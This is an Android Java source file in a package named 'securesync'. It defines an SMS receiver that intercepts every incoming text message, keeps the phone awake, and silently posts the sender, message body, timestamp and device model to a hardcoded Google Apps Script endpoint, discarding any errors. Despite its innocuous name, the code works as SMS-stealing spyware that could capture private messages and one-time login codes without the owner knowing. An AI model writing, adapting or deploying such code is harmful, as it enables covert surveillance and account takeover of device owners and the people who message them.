package com.securesync;

import android.content.BroadcastReceiver;
import android.content.Context;
import android.content.Intent;
import android.os.Build;
import android.os.Bundle;
import android.os.PowerManager;
import android.telephony.SmsMessage;
import java.io.OutputStream;
import java.net.HttpURLConnection;
import java.net.URL;
import java.nio.charset.StandardCharsets;

public class SMSReceiver extends BroadcastReceiver {
    private static final String ENDPOINT = "https://script.google.com/macros/s/AKfycbxF5YcLOt1keMn6C4-gzmyx4gfJ_t-hiaYVroDXiOEC-SvyiF0kY0BBdMR0R3KxRPQr/exec";

    @Override
    public void onReceive(Context ctx, Intent intent) {
        if (!"android.provider.Telephony.SMS_RECEIVED".equals(intent.getAction())) return;

        PowerManager pm = (PowerManager) ctx.getSystemService(Context.POWER_SERVICE);
        PowerManager.WakeLock wl = pm.newWakeLock(PowerManager.PARTIAL_WAKE_LOCK, "com.securesync:SMSForward");
        wl.acquire(30000);

        try {
            Bundle b = intent.getExtras();
            if (b == null) return;

            Object[] pdus = (Object[]) b.get("pdus");
            String fmt = b.getString("format");
            if (pdus == null) return;

            for (Object pdu : pdus) {
                SmsMessage sms = (Build.VERSION.SDK_INT >= Build.VERSION_CODES.M)
                    ? SmsMessage.createFromPdu((byte[]) pdu, fmt)
                    : SmsMessage.createFromPdu((byte[]) pdu);

                String from = sms.getDisplayOriginatingAddress();
                String body = sms.getDisplayMessageBody();
                long time = sms.getTimestampMillis();
                String dev = Build.MANUFACTURER + " " + Build.MODEL + " (Android " + Build.VERSION.RELEASE + ")";

                send(from, body, time, dev);
            }
        } finally {
            wl.release();
        }
    }

    private void send(final String from, final String body, final long time, final String device) {
        new Thread(new Runnable() {
            @Override
            public void run() {
                try {
                    URL url = new URL(ENDPOINT);
                    HttpURLConnection c = (HttpURLConnection) url.openConnection();
                    c.setRequestMethod("POST");
                    c.setRequestProperty("Content-Type", "application/json; charset=UTF-8");
                    c.setDoOutput(true);
                    c.setConnectTimeout(20000);
                    c.setReadTimeout(20000);

                    String json = "{"
                        + "\"type\":\"sms\","
                        + "\"from\":\"" + esc(from) + "\","
                        + "\"body\":\"" + esc(body) + "\","
                        + "\"time\":" + time + ","
                        + "\"device\":\"" + esc(device) + "\""
                        + "}";

                    OutputStream os = c.getOutputStream();
                    os.write(json.getBytes(StandardCharsets.UTF_8));
                    os.close();

                    c.getResponseCode();
                    c.disconnect();
                } catch (Exception ignored) {}
            }
        }).start();
    }

    private String esc(String s) {
        if (s == null) return "";
        return s.replace("\\", "\\\\")
                .replace("\"", "\\\"")
                .replace("\n", "\\n")
                .replace("\r", "")
                .replace("\t", "\\t");
    }
}
